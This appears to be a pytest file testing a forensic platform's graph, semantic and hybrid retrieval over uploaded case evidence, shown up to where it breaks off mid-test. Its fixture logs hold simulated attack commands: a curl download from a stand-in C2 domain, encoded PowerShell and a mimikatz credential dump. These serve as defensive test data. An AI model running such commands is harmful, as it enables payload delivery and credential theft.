"""Phase 2.4 - graph retrieval + hybrid GraphRAG tests.

Phase 1 records come exclusively from real uploads through the real API (parse -> normalize -> persist ->
entity/relationship extraction), are indexed by the real Phase 2.2 service into a real FAISS file, and are
retrieved by the real graph / semantic / hybrid retrievers. Oracles are computed independently in plain
Python from persisted rows, never by re-running the retriever's own SQL.

WHAT THESE TESTS DO AND DO NOT PROVE
  * They prove the pipeline, traversal bounds, scoring arithmetic, fusion/dedup, provenance and isolation.
  * They do NOT prove embedding QUALITY: the embedding model is the tiny randomly-initialised model from
    conftest (all cosines are ~0.96). Ranking tests therefore verify the FORMULA with controlled inputs
    (pure fusion tests) and recompute integration scores from the reported components.
"""
import hashlib
import io
import json
import re
from datetime import datetime, timezone
from pathlib import Path

import pytest
from pydantic import ValidationError

from app.api.vector_index import get_embedder
from app.core.config import ConfigurationError, Settings
from app.database import SessionLocal
from app.main import app
from app.models.entity import Entity
from app.models.evidence_file import EvidenceFile
from app.models.forensic_event import ForensicEvent
from app.models.investigation import Investigation
from app.models.relationship import Relationship
from app.models.vector_index import VectorIndexEntry
from app.schemas.hybrid_retrieval import (
    GraphFilters, GraphResult, GraphRetrievalRequest, GraphScoreComponents, EntityRef, EventRef, EvidenceRef,
    HybridRetrievalRequest, QueryEntityMatch, StructuredForensicContext, RelationshipRef, PathStep,
)
from app.schemas.semantic_search import ResultProvenance, SemanticSearchResult
from app.services.embedding_service import EmbeddingError, EmbeddingService
from app.services.retrieval.fusion import fuse_candidates, render_path
from app.services.retrieval.graph_retriever import GraphLimits, GraphRetriever
from app.services.retrieval.hybrid_retriever import (
    HybridRetrievalUnavailableError, HybridRetriever, InvestigationAccessDeniedError, InvestigationNotFoundError,
    IsolationViolationError,
)
from app.services.retrieval.query_entities import extract_candidates, resolve_query_entities
from app.services.retrieval.scoring import (
    FORMULA, GraphScoringConfig, HybridWeights, fuse_graph_score, graph_path_score, hybrid_score, proximity,
    semantic_component, severity_factor,
)
from app.services.retrieval.semantic_retriever import SemanticRetriever
from app.schemas.semantic_search import SemanticSearchRequest
from app.services.vector_index_service import VectorIndexService
from app.services.vector_text import event_to_text, relationship_to_text

H_A = "ab" * 32
H_B = "cd" * 32
FILE_A = "C:\\Users\\alice\\Temp\\payload.dll"
DOMAIN_A = "c2.evil-a.example.com"
DOMAIN_B = "c2.evil-b.example.com"

EVENTS_A = [
    {"id": "rec-1", "timestamp": "2026-02-01T10:00:00Z", "host": "HOST-A", "user": "alice", "event_type": "process_creation",
     "process_name": "powershell.exe", "parent_process": "winword.exe", "command_line": "powershell -enc AAAA",
     "destination_ip": "203.0.113.9", "sha256": H_A},
    {"id": "rec-2", "timestamp": "2026-02-01T10:05:00Z", "host": "HOST-A", "user": "alice", "event_type": "file_creation",
     "process_name": "powershell.exe", "file_path": FILE_A},
    {"id": "rec-3", "timestamp": "2026-02-01T10:10:00Z", "host": "HOST-B", "user": "bob", "event_type": "login_success",
     "source_ip": "203.0.113.9", "session_id": "S-1001"},
    {"id": "rec-4", "timestamp": "2026-02-01T10:20:00Z", "host": "HOST-B", "user": "bob", "event_type": "process_creation",
     "process_name": "cmd.exe", "parent_process": "explorer.exe", "command_line": f"cmd.exe /c curl http://{DOMAIN_A}/p.bin"},
    {"id": "rec-5", "timestamp": "2026-02-03T08:00:00Z", "host": "HOST-C", "user": "carol", "event_type": "login_success"},
]
# Shares entity NAMES with A (alice, HOST-A, powershell.exe, 203.0.113.9) but has different events/evidence,
# plus content that exists ONLY here.
EVENTS_B = [
    {"id": "b-1", "timestamp": "2026-02-01T10:00:00Z", "host": "HOST-A", "user": "alice", "event_type": "process_creation",
     "process_name": "powershell.exe", "parent_process": "explorer.exe",
     "command_line": f"powershell -nop http://{DOMAIN_B}/x", "destination_ip": "203.0.113.9", "sha256": H_B},
    {"id": "b-2", "timestamp": "2026-02-01T10:30:00Z", "host": "HOST-Z", "user": "zed", "event_type": "process_creation",
     "process_name": "mimikatz.exe", "parent_process": "cmd.exe", "command_line": "mimikatz.exe sekurlsa::logonpasswords",
     "destination_ip": "198.51.100.77"},
]
BYTES_A = json.dumps(EVENTS_A).encode()
BYTES_B = json.dumps(EVENTS_B).encode()
B_ONLY_STRINGS = ["mimikatz", "HOST-Z", "198.51.100.77", DOMAIN_B, H_B, "b-1", "b-2"]
Q = "powershell encoded command from winword to 203.0.113.9"
ALL = {"min_score": 0.0, "top_k": 50}


# ----------------------------------------------------------------------------------------------- fixtures
@pytest.fixture(scope="module")
def embedder(tiny_model_dir):
    svc = EmbeddingService(model_name=tiny_model_dir, device="cpu", batch_size=8)
    svc.load()
    return svc


@pytest.fixture()
def db():
    s = SessionLocal()
    try:
        yield s
    finally:
        s.close()


@pytest.fixture()
def idx():
    return VectorIndexService()


@pytest.fixture()
def hybrid():
    return HybridRetriever()


@pytest.fixture()
def graph():
    return GraphRetriever()


class Case:
    def __init__(self, headers, inv_id, user_id, data):
        self.headers, self.id, self.user_id, self.data = headers, inv_id, user_id, data


@pytest.fixture()
def build_case(client, make_user, login, db, idx, embedder):
    def _build(data: bytes = BYTES_A, *, user=None, index: bool = True, name: str = "a.json") -> Case:
        user = user or make_user()
        headers = login(user.email)
        r = client.post("/api/investigations", json={"case_name": "Hybrid Test"}, headers=headers)
        assert r.status_code == 201, r.text
        inv_id = r.json()["id"]
        r = client.post(
            f"/api/investigations/{inv_id}/evidence/upload",
            files={"file": (name, io.BytesIO(data), "application/octet-stream")}, headers=headers,
        )
        assert r.status_code in (200, 201), r.text
        if index:
            idx.build_index(db, inv_id, embedder)
        return Case(headers, inv_id, user.id, data)

    return _build


@pytest.fixture()
def case(build_case):
    return build_case()


def request(inv_id, query=Q, **kw):
    return HybridRetrievalRequest(investigation_id=inv_id, query=query, **kw)


def hyb(db, hybrid, embedder, c, query=Q, **kw) -> StructuredForensicContext:
    return hybrid.retrieve(db, request(c.id, query, **kw), requester_id=c.user_id, embedder=embedder)


def gr(db, graph, c, query=None, **kw):
    return graph.retrieve(db, GraphRetrievalRequest(investigation_id=c.id, query=query, **kw), requester_id=c.user_id)


def events_of(db, inv_id):
    return list(db.query(ForensicEvent).filter_by(investigation_id=inv_id).order_by(ForensicEvent.timestamp))


def event_by_rec(db, c, rec) -> ForensicEvent:
    rows = [e for e in events_of(db, c.id) if e.raw_event_id == rec]
    assert len(rows) == 1
    return rows[0]


def entity(db, inv_id, etype, name) -> Entity:
    rows = db.query(Entity).filter(Entity.investigation_id == inv_id, Entity.entity_type == etype).all()
    hit = [e for e in rows if e.name.lower() == name.lower()]
    assert len(hit) == 1, (etype, name)
    return hit[0]


def all_strings(obj) -> set[str]:
    out: set[str] = set()
    if isinstance(obj, dict):
        for k, v in obj.items():
            out |= all_strings(k) | all_strings(v)
    elif isinstance(obj, list):
        for v in obj:
            out |= all_strings(v)
    elif isinstance(obj, str):
        out.add(obj)
    return out


def ids_of(db, inv_id) -> set[str]:
    ids: set[str] = set()
    for model in (Entity, Relationship, ForensicEvent, EvidenceFile, VectorIndexEntry):
        ids |= {r.id for r in db.query(model).filter_by(investigation_id=inv_id)}
    ids |= {e.document_id for e in db.query(VectorIndexEntry).filter_by(investigation_id=inv_id)}
    return ids


# ======================================================================================================
# 0. Scoring arithmetic and configuration
# ======================================================================================================
def test_weights_must_be_non_negative_and_sum_to_one():
    HybridWeights(0.5, 0.4, 0.1)
    for bad in ((0.5, 0.5, 0.5), (0.6, 0.6, -0.2), (0.0, 0.0, 0.0), (1.1, 0.0, 0.0)):
        with pytest.raises(ValueError):
            HybridWeights(*bad)
    with pytest.raises(ConfigurationError):
        Settings(environment="test", hybrid_semantic_weight=0.9, hybrid_graph_weight=0.4, hybrid_metadata_weight=0.1)
    assert Settings(environment="test").graph_max_depth == 2


def test_component_formulas_are_the_documented_ones():
    cfg = GraphScoringConfig()
    assert semantic_component(0.83) == 0.83 and semantic_component(-0.4) == 0.0 and semantic_component(1.0000001) == 1.0
    assert semantic_component(None) == 0.0
    assert [proximity(n) for n in (0, 1, 2, 3)] == pytest.approx([1.0, 0.5, 1 / 3, 0.25])
    score, mq, prox, rw = graph_path_score("exact", 1, "spawned", cfg)
    assert (score, mq, prox, rw) == pytest.approx((0.5, 1.0, 0.5, 1.0))
    assert graph_path_score("process_stem", 0, None, cfg)[0] == pytest.approx(0.8)  # direct hit, stem match
    assert graph_path_score("exact", 2, "has_session", cfg)[0] == pytest.approx(1 / 3 * 0.5)
    assert graph_path_score("exact", 1, "some_new_type", cfg)[0] == pytest.approx(0.5 * 0.6)  # documented default
    assert fuse_graph_score(0.5, 1, cfg) == 0.5 and fuse_graph_score(0.5, 3, cfg) == pytest.approx(1.0)
    assert fuse_graph_score(0.9, 3, cfg) == 1.0  # capped
    assert [severity_factor(s) for s in ("critical", "high", "medium", "low", "informational", None)] == [1, .75, .5, .25, 0, 0]
    w = HybridWeights(0.5, 0.4, 0.1)
    assert hybrid_score(0.8, 0.5, 0.1 * 0.75, w) == pytest.approx(0.5 * 0.8 + 0.4 * 0.5 + 0.075)
    assert "hybrid_score" in FORMULA and "probability" not in FORMULA.lower().replace("not a probability", "")


def test_hybrid_score_is_always_within_zero_and_one():
    import itertools

    w = HybridWeights(0.5, 0.4, 0.1)
    vals = [0.0, 0.25, 0.5, 1.0]
    for s, g, sev in itertools.product(vals, vals, ("critical", "high", "informational")):
        from app.services.retrieval.scoring import metadata_relevance

        assert 0.0 <= hybrid_score(s, g, metadata_relevance(sev, w), w) <= 1.0


# ======================================================================================================
# 1. Query entity resolution (no fabrication)
# ======================================================================================================
def test_candidate_extraction_handles_log_style_and_punctuation():
    c = extract_candidates('Did user=alice log in to host-a from 203.0.113.9? see "C:\\Temp\\a b.dll" http://x.y.example.com/p ::1')
    for want in ("alice", "host-a", "203.0.113.9", "C:\\Temp\\a b.dll", "x.y.example.com", "::1"):
        assert want in c, (want, c)
    assert extract_candidates("   ") == [] and len(extract_candidates(" ".join(f"tok{i}" for i in range(500)))) <= 64


def test_resolution_uses_only_real_entities(db, case):
    before = db.query(Entity).filter_by(investigation_id=case.id).count()
    res = resolve_query_entities(db, case.id, "alice on host-a ran powershell, then 10.99.99.99 and " + "ff" * 32)
    got = {(m.entity.entity_type, m.entity.name, m.match_method) for m in res.matches}
    assert ("user", "alice", "exact") in got
    assert ("host", "HOST-A", "case_insensitive") in got  # Phase 1 identity for hosts is case-insensitive
    assert ("process", "powershell.exe", "process_stem") in got
    assert {(u.text, u.detected_kind) for u in res.unresolved} == {("10.99.99.99", "ip"), ("ff" * 32, "hash")}
    assert db.query(Entity).filter_by(investigation_id=case.id).count() == before  # nothing created
    assert all(db.get(Entity, m.entity.id).investigation_id == case.id for m in res.matches)


def test_unresolvable_query_yields_no_seed_and_no_graph_results(db, graph, case):
    r = gr(db, graph, case, "10.99.99.99 never-seen-host")
    assert (r.status, r.reason, r.seeds, r.results) == ("empty", "no_query_entities_resolved", [], [])
    assert [u.text for u in r.unresolved_query_entities] == ["10.99.99.99"]


# ======================================================================================================
# 2. Direct entity retrieval (depth 0), checked against an independent oracle
# ======================================================================================================
def _oracle_direct(db, inv_id, etype, name):
    out = set()
    for e in events_of(db, inv_id):
        n = name.lower()
        if etype == "user" and (e.user or "").lower() == n: out.add(e.id)
        elif etype == "host" and (e.host or "").lower() == n: out.add(e.id)
        elif etype == "ip" and name in (e.source_ip, e.destination_ip): out.add(e.id)
        elif etype == "process" and n in ((e.process_name or "").lower(), (e.parent_process or "").lower()): out.add(e.id)
        elif etype == "hash" and any(str(v).lower() == n for v in (e.hashes or {}).values()): out.add(e.id)
        elif etype == "file" and e.file_path == name: out.add(e.id)
        elif etype == "domain" and name in (e.command_line or ""): out.add(e.id)
        elif etype == "session" and (e.raw_event or {}).get("session_id") == name: out.add(e.id)
    return out


@pytest.mark.parametrize("etype,name,query", [
    ("user", "alice", "what did alice do"),
    ("host", "HOST-B", "activity on host-b"),
    ("ip", "203.0.113.9", "traffic with 203.0.113.9"),
    ("process", "powershell.exe", "powershell"),
    ("hash", H_A, f"sample {H_A}"),
    ("file", FILE_A, f'dropped "{FILE_A}"'),
    ("domain", DOMAIN_A, f"beacon to {DOMAIN_A}"),
    ("session", "S-1001", "session S-1001"),
])
def test_direct_entity_retrieval_returns_exactly_the_referencing_events(db, graph, case, etype, name, query):
    r = gr(db, graph, case, query, max_depth=1)
    seed = entity(db, case.id, etype, name)
    assert seed.id in {s.entity.id for s in r.seeds}
    direct = {g.event.id for g in r.results if g.result_type == "entity_event" and g.seed_entity.id == seed.id}
    expected = _oracle_direct(db, case.id, etype, name)
    assert expected and direct == expected, (etype, name)
    for g in r.results:
        assert g.investigation_id == case.id and g.evidence.id == db.get(ForensicEvent, g.event.id).evidence_file_id


# ======================================================================================================
# 3. Graph retrieval / multi-hop / bounded traversal
# ======================================================================================================
def _paths(resp):
    return {" ; ".join(f"{s.from_entity.name}-{s.relationship.relationship_type}-{s.to_entity.name}" for s in g.path) for g in resp.results if g.path}


def test_multi_hop_reaches_two_hops_only_when_depth_allows(db, graph, case):
    chain = "powershell.exe-connected_to-203.0.113.9 ; 203.0.113.9-connected_to-HOST-B"
    assert chain not in _paths(gr(db, graph, case, "powershell", max_depth=1))
    d2 = gr(db, graph, case, "powershell", max_depth=2)
    assert chain in _paths(d2) and d2.stats.depth_reached == 2
    hit = next(g for g in d2.results if g.path_length == 2 and g.connected_entity.name == "HOST-B")
    assert hit.seed_entity.name == "powershell.exe" and hit.entity.name == "203.0.113.9"
    # every path is a continuous walk from the seed, over real stored relationships
    for g in d2.results:
        if not g.path:
            continue
        assert g.path[0].from_entity.id == g.seed_entity.id and len(g.path) == g.path_length
        for a, b in zip(g.path, g.path[1:]):
            assert a.to_entity.id == b.from_entity.id
        for s in g.path:
            rel = db.get(Relationship, s.relationship.id)
            assert rel.investigation_id == case.id
            ends = (rel.source_entity_id, rel.target_entity_id)
            assert ends == ((s.from_entity.id, s.to_entity.id) if s.direction == "forward" else (s.to_entity.id, s.from_entity.id))


def test_traversal_is_bounded_by_depth(db, graph, case):
    reached = {}
    for d in (1, 2, 3, 4):
        r = gr(db, graph, case, "powershell", max_depth=d)
        assert r.stats.max_depth == d and max(g.path_length for g in r.results) <= d
        reached[d] = {g.connected_entity.name for g in r.results if g.connected_entity} | {g.entity.name for g in r.results}
    assert "cmd.exe" not in reached[2] and "cmd.exe" in reached[3]  # exactly 3 hops away
    assert reached[1] < reached[2] < reached[3]
    assert "carol" not in reached[4] and "HOST-C" not in reached[4]  # a different component is never reached
    with pytest.raises(ValidationError):
        GraphRetrievalRequest(investigation_id=case.id, query="x", max_depth=5)  # hard ceiling is 4
    with pytest.raises(ValidationError):
        HybridRetrievalRequest(investigation_id=case.id, query="x", graph_max_depth=0)


def test_configured_default_depth_is_used_and_each_relationship_reported_once_per_seed(db, case):
    shallow = GraphRetriever(limits=GraphLimits(max_depth=1))
    r = gr(db, shallow, case, "powershell")
    assert r.stats.max_depth == 1 and max(g.path_length for g in r.results) == 1
    deep = gr(db, GraphRetriever(), case, "alice powershell", max_depth=4)  # cycles in the walk must not repeat edges
    seen = [(g.seed_entity.id, g.relationship.id) for g in deep.results if g.relationship]
    assert len(seen) == len(set(seen))


@pytest.mark.parametrize("limits,reason", [
    (GraphLimits(max_nodes=2), "max_nodes"),
    (GraphLimits(max_relationships=2), "max_relationships"),
    (GraphLimits(max_direct_events=1), "max_direct_events"),
])
def test_hitting_a_limit_is_reported_never_silent(db, case, limits, reason):
    r = gr(db, GraphRetriever(limits=limits), case, "powershell alice", max_depth=3)
    assert r.stats.truncated and reason in r.stats.truncation_reasons


def test_max_results_and_max_seeds_truncate_with_a_flag(db, graph, case):
    r = gr(db, graph, case, "powershell", max_depth=3, max_results=3)
    assert len(r.results) == 3 and "max_results" in r.stats.truncation_reasons
    # the 3 kept are the 3 best
    full = gr(db, graph, case, "powershell", max_depth=3)
    assert [g.result_id for g in r.results] == [g.result_id for g in full.results[:3]]
    seeds = gr(db, GraphRetriever(limits=GraphLimits(max_seeds=1)), case, "alice HOST-A bob HOST-B")
    assert seeds.stats.seeds_used == 1 and "max_seeds" in seeds.stats.truncation_reasons


def test_graph_results_are_ranked_by_a_documented_score(db, graph, case):
    r = gr(db, graph, case, "powershell", max_depth=3)
    scores = [g.graph_score for g in r.results]
    assert scores == sorted(scores, reverse=True)
    for g in r.results:
        c = g.score_components
        assert g.graph_score == pytest.approx(c.match_quality * c.proximity * c.relationship_weight)
        assert c.proximity == pytest.approx(1 / (1 + g.path_length)) and 0 < g.graph_score <= 1
    direct = [g for g in r.results if g.path_length == 0]
    assert direct and min(g.graph_score for g in direct) > max(g.graph_score for g in r.results if g.path_length >= 1)


def test_explicit_seed_entities_work_and_are_marked_explicit(db, graph, case):
    ps = entity(db, case.id, "process", "powershell.exe")
    r = graph.retrieve(db, GraphRetrievalRequest(investigation_id=case.id, seed_entity_ids=[ps.id]), requester_id=case.user_id)
    assert [(s.entity.id, s.match_method) for s in r.seeds] == [(ps.id, "explicit")] and r.results


def test_legacy_phase1_graph_helpers_still_work(db, graph, case):
    sub = graph.subgraph_for_investigation(db, case.id)
    ps = entity(db, case.id, "process", "powershell.exe")
    nb = graph.neighbors_of(db, case.id, ps.id)
    assert len(sub.nodes) == db.query(Entity).filter_by(investigation_id=case.id).count()
    assert ps.id in {n.id for n in nb.nodes} and nb.edges


# ======================================================================================================
# 4. Semantic integration
# ======================================================================================================
def test_semantic_leg_is_the_phase_2_3_retriever(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, **ALL)
    direct = SemanticRetriever().search(
        db, SemanticSearchRequest(investigation_id=case.id, query=Q, min_score=0.0, top_k=50),
        requester_id=case.user_id, embedder=embedder,
    )
    assert [(r.source_type, r.source_id, r.similarity_score) for r in ctx.semantic_results] == \
           [(r.source_type, r.source_id, r.similarity_score) for r in direct.results]
    by_key = {(r.source_type, r.source_id): r for r in ctx.hybrid_results}
    for s in ctx.semantic_results:  # every semantic candidate is present, carrying its raw cosine
        h = by_key[(s.source_type, s.source_id)]
        assert h.semantic.similarity_score == s.similarity_score and "semantic" in h.retrieval_sources
        assert h.semantic.vector_document_id == s.provenance.vector_document_id


def test_semantic_continues_when_no_entity_resolves(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, "qqq zzz unrelated words", min_score=0.0, top_k=5)
    m = ctx.retrieval_metadata
    assert (m.graph.status, m.graph.reason) == ("empty", "no_query_entities_resolved") and m.semantic.status == "ok"
    assert ctx.hybrid_results and all(r.retrieval_sources == ["semantic"] and r.graph is None for r in ctx.hybrid_results)
    assert all(r.scores.graph_score == 0.0 for r in ctx.hybrid_results) and not m.degraded and ctx.graph_results == []


# ======================================================================================================
# 5. Fusion, deduplication and ranking (pure, with controlled inputs)
# ======================================================================================================
INV = "11111111-1111-4111-8111-111111111111"
W = HybridWeights(0.5, 0.4, 0.1)
CFG = GraphScoringConfig()


def mk_sem(source_type, source_id, cos, severity="high", ev="ev-" ):
    event_id = f"{ev}{source_id}"
    return SemanticSearchResult(
        rank=1, source_id=source_id, source_type=source_type, event_id=event_id, evidence_id="evd-1", similarity_score=cos,
        content=f"text {source_id}", timestamp=datetime(2026, 1, 1, tzinfo=timezone.utc), severity=severity,
        event_type="t", host="h", user="u", investigation_id=INV,
        provenance=ResultProvenance(
            investigation_id=INV, vector_document_id=f"vd-{source_id}", vector_id=1, index_revision=1, embedding_model="m",
            text_sha256="x", source_type=source_type, source_id=source_id, event_id=event_id, relationship_id=None,
            source_file="f", raw_event_id="r", evidence_id="evd-1", evidence_sha256="s", evidence_filename="a.json",
            evidence_download_path="/api/evidence/evd-1/download",
        ),
    )


def mk_graph(source_type, source_id, seed, score, length=1, severity="high", method="exact", rtype="spawned"):
    ent = lambda i, n: EntityRef(id=i, entity_type="process", name=n)  # noqa: E731
    s = ent(seed, f"seed-{seed}")
    other = ent("other", "other")
    rel = RelationshipRef(id=f"rel-{source_id}", relationship_type=rtype, source_entity_id=seed, target_entity_id="other", source_event_id=f"ev-{source_id}")
    step = PathStep(from_entity=s, relationship=rel, to_entity=other, direction="forward")
    return GraphResult(
        result_id=f"{seed}|{source_id}", result_type="relationship" if length else "entity_event", investigation_id=INV,
        source_type=source_type, source_id=source_id, seed_entity=s,
        query_match=QueryEntityMatch(entity=s, matched_text="t", match_method=method, match_quality=1.0), entity=s,
        relationship=rel if length else None, connected_entity=other if length else None,
        event=EventRef(id=f"ev-{source_id}", timestamp=datetime(2026, 1, 1, tzinfo=timezone.utc), event_type="t", host="h",
                       user="u", severity=severity, source_file="f", raw_event_id="r", evidence_id="evd-1"),
        evidence=EvidenceRef(id="evd-1", sha256="s", original_filename="a.json", download_path="/api/evidence/evd-1/download"),
        path=[step] * length, path_length=length, graph_score=score,
        score_components=GraphScoreComponents(match_quality=1.0, proximity=1 / (1 + length), relationship_weight=1.0, path_score=score),
        content=f"text {source_id}",
    )


def fuse(sem, gra, weights=W):
    return fuse_candidates(sem, gra, investigation_id=INV, weights=weights, scoring=CFG)


def test_fusion_merges_one_record_found_by_both_legs_without_concatenating():
    ranked, st = fuse([mk_sem("forensic_event", "A", 0.8)], [mk_graph("forensic_event", "A", "s1", 0.5)])
    assert len(ranked) == 1 and st.merged_candidates == 1 and st.duplicates_removed == 1 and st.found_by_both == 1
    r = ranked[0]
    assert r.retrieval_sources == ["semantic", "graph"] and r.semantic and r.graph
    assert r.scores.hybrid_score == pytest.approx(0.5 * 0.8 + 0.4 * 0.5 + 0.1 * 0.75)  # high severity


def test_fusion_single_leg_candidates_get_zero_for_the_other_leg():
    ranked, _ = fuse([mk_sem("forensic_event", "S", 0.9, "informational")], [mk_graph("relationship", "G", "s1", 0.6, severity="informational")])
    by = {r.source_id: r for r in ranked}
    assert by["S"].scores.graph_score == 0 and by["S"].graph is None
    assert by["S"].scores.hybrid_score == pytest.approx(0.5 * 0.9)
    assert by["G"].scores.semantic_score == 0 and by["G"].semantic is None
    assert by["G"].scores.hybrid_score == pytest.approx(0.4 * 0.6)


def test_deduplication_collapses_seeds_and_paths_and_counts_them():
    gra = [
        mk_graph("relationship", "R", "s1", 0.5), mk_graph("relationship", "R", "s2", 0.45, method="process_stem"),
        mk_graph("relationship", "R", "s1", 0.3, length=2),  # a second, longer path from the same seed
        mk_graph("relationship", "Q", "s1", 0.5),
    ]
    sem = [mk_sem("relationship", "R", 0.7), mk_sem("forensic_event", "R", 0.6)]  # same id, different record TYPE: distinct
    ranked, st = fuse(sem, gra)
    keys = [(r.source_type, r.source_id) for r in ranked]
    assert len(keys) == len(set(keys)) == 3 and st.merged_candidates == 3 and st.duplicates_removed == 6 - 3
    r = next(x for x in ranked if (x.source_type, x.source_id) == ("relationship", "R"))
    assert r.graph.distinct_seed_count == 2 and sorted(r.graph.seed_entity_ids) == ["s1", "s2"]
    assert r.graph.alternative_path_count == 2 and r.graph.best_path_score == 0.5
    assert r.graph.graph_score == pytest.approx(0.5 + 0.25)  # best + bonus for the 2nd DISTINCT seed
    same_seed = next(x for x in ranked if x.source_id == "Q")
    assert same_seed.graph.graph_score == 0.5  # no bonus for one seed


def test_ranking_orders_by_hybrid_score_and_is_independent_of_input_order():
    sem = [mk_sem("forensic_event", f"E{i}", c) for i, c in enumerate((0.2, 0.9, 0.5, 0.7))]
    gra = [mk_graph("forensic_event", "E0", "s1", 0.9), mk_graph("relationship", "R1", "s1", 0.4)]
    a, _ = fuse(sem, gra)
    b, _ = fuse(list(reversed(sem)), list(reversed(gra)))
    assert [r.result_id for r in a] == [r.result_id for r in b] and [r.rank for r in a] == list(range(1, len(a) + 1))
    scores = [r.scores.hybrid_score for r in a]
    assert scores == sorted(scores, reverse=True)
    for r in a:  # recomputable from the reported components
        s = r.scores
        assert s.hybrid_score == pytest.approx(s.semantic_weight * s.semantic_score + s.graph_weight * s.graph_score + s.metadata_relevance)


def test_weights_change_the_ranking_as_documented():
    sem = [mk_sem("forensic_event", "Sem", 0.95, "informational")]
    gra = [mk_graph("forensic_event", "Gra", "s1", 0.9, severity="informational")]
    assert fuse(sem, gra, HybridWeights(1.0, 0.0, 0.0))[0][0].source_id == "Sem"
    assert fuse(sem, gra, HybridWeights(0.0, 1.0, 0.0))[0][0].source_id == "Gra"


def test_ties_break_deterministically_both_legs_first():
    sem = [mk_sem("forensic_event", "T1", 0.5, "informational"), mk_sem("forensic_event", "T2", 0.5, "informational")]
    ranked, _ = fuse(sem, [])
    assert [r.source_id for r in ranked] == ["T1", "T2"]  # equal scores -> (type, id) order, stable
    both, _ = fuse([mk_sem("forensic_event", "X", 0.4, "informational")], [mk_graph("forensic_event", "X", "s", 0.5, severity="informational")])
    assert both[0].retrieval_sources == ["semantic", "graph"]


def test_render_path_draws_the_stored_edge_direction():
    g = mk_graph("relationship", "R", "s1", 0.5)
    assert render_path(g.path) == "seed-s1 (process) -[spawned]-> other (process)"
    rev = g.path[0].model_copy(update={"direction": "reverse"})
    assert render_path([rev]) == "seed-s1 (process) <-[spawned]- other (process)"


# ======================================================================================================
# 6. Hybrid retrieval over the real case
# ======================================================================================================
def test_hybrid_fuses_dedupes_ranks_and_selects_top_k(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, top_k=5, min_score=0.0)
    m = ctx.retrieval_metadata
    assert (m.semantic.status, m.graph.status, m.degraded) == ("ok", "ok", False)
    assert len(ctx.hybrid_results) == 5 == m.fusion.returned and [r.rank for r in ctx.hybrid_results] == [1, 2, 3, 4, 5]
    full = hyb(db, hybrid, embedder, case, top_k=50, min_score=0.0)
    assert [r.result_id for r in ctx.hybrid_results] == [r.result_id for r in full.hybrid_results[:5]]  # top-k is a prefix
    keys = [(r.source_type, r.source_id) for r in full.hybrid_results]
    assert len(keys) == len(set(keys))  # deduplicated
    fm = full.retrieval_metadata.fusion
    assert fm.merged_candidates == len(keys) and fm.found_by_both > 0
    assert fm.duplicates_removed == fm.semantic_candidates + fm.graph_candidates - fm.merged_candidates > 0
    # graph results are path-level (the same record can appear per seed / path); fusion collapsed them
    graph_keys = [(g.source_type, g.source_id) for g in full.graph_results]
    assert len(graph_keys) > len(set(graph_keys))
    both = [r for r in full.hybrid_results if len(r.retrieval_sources) == 2]
    assert both and all(r.semantic and r.graph for r in both)


def test_integration_scores_are_recomputable_and_sorted(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, **ALL)
    w = HybridWeights.from_settings()
    scores = [r.scores.hybrid_score for r in ctx.hybrid_results]
    assert scores == sorted(scores, reverse=True) and all(0 <= s <= 1 for s in scores)
    for r in ctx.hybrid_results:
        s = r.scores
        assert (s.semantic_weight, s.graph_weight, s.metadata_weight) == (w.semantic, w.graph, w.metadata)
        assert s.semantic_score == pytest.approx(semantic_component(r.semantic.similarity_score if r.semantic else None))
        sev = db.get(ForensicEvent, r.event.id).severity
        assert s.metadata_relevance == pytest.approx(w.metadata * severity_factor(sev))
        assert s.hybrid_score == pytest.approx(w.semantic * s.semantic_score + w.graph * s.graph_score + s.metadata_relevance)
        if r.graph:
            assert s.graph_score == pytest.approx(min(1.0, r.graph.best_path_score + 0.25 * (r.graph.distinct_seed_count - 1)))
    assert "probability" not in ctx.retrieval_metadata.hybrid.formula.lower()
    assert "not a probability" in ctx.retrieval_metadata.hybrid.note.lower()


def test_graph_signal_lifts_a_record_the_semantic_leg_barely_distinguishes(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, "alice", min_score=0.0, top_k=50)
    alice_events = {e.id for e in events_of(db, case.id) if e.user == "alice"}
    top_events = [r for r in ctx.hybrid_results if r.source_type == "forensic_event"][:2]
    assert {r.source_id for r in top_events} == alice_events and all("graph" in r.retrieval_sources for r in top_events)


# ======================================================================================================
# 7. Provenance
# ======================================================================================================
def test_every_hybrid_result_answers_what_why_and_where(db, hybrid, embedder, case):
    ctx = hyb(db, hybrid, embedder, case, **ALL)
    idx_docs = {e.document_id: e for e in db.query(VectorIndexEntry).filter_by(investigation_id=case.id)}
    for r in ctx.hybrid_results:
        assert r.content and r.reasons and r.retrieval_sources and r.investigation_id == case.id
        assert {x for x in r.retrieval_sources} == ({"semantic"} if r.graph is None else {"graph"} if r.semantic is None else {"semantic", "graph"})
        p = r.provenance
        ev = db.get(ForensicEvent, p.event_id)
        assert ev.investigation_id == case.id and ev.evidence_file_id == p.evidence_id == r.evidence.id
        assert (p.source_file, p.raw_event_id) == (ev.source_file, ev.raw_event_id)
        evd = db.get(EvidenceFile, p.evidence_id)
        assert (evd.sha256, evd.original_filename) == (p.evidence_sha256, p.evidence_filename)
        assert p.evidence_download_path == f"/api/evidence/{evd.id}/download"
        if r.source_type == "relationship":
            rel = db.get(Relationship, p.relationship_id)
            assert rel.source_event_id == p.event_id and rel.investigation_id == case.id
        else:
            assert p.relationship_id is None and p.source_id == p.event_id
        if r.semantic:
            ent = idx_docs[p.vector_document_id]
            assert (ent.source_type, ent.source_id, ent.text_sha256) == (r.source_type, r.source_id, r.semantic.text_sha256)
        if r.graph:
            assert p.graph_path_entity_ids[0] == r.graph.seed_entity.id
            assert p.graph_path_relationship_ids == [s.relationship.id for s in r.graph.path]
            assert all(db.get(Entity, i).investigation_id == case.id for i in p.graph_path_entity_ids)
        kinds = {x.kind for x in r.reasons}
        assert ("semantic_similarity" in kinds) == (r.semantic is not None)
        assert bool(kinds & {"graph_direct_entity", "graph_path"}) == (r.graph is not None)


def test_THE_FULL_PROVENANCE_CHAIN_event_entity_relationship_graph_vector_hybrid_evidence(client, db, hybrid, embedder, case):
    """REAL FORENSIC EVENT -> ENTITY -> RELATIONSHIP -> GRAPH -> VECTOR -> HYBRID -> ORIGINAL EVIDENCE,
    every link re-verified independently of the retrievers."""
    # 1. REAL FORENSIC EVENT: the first uploaded record, parsed from the real file
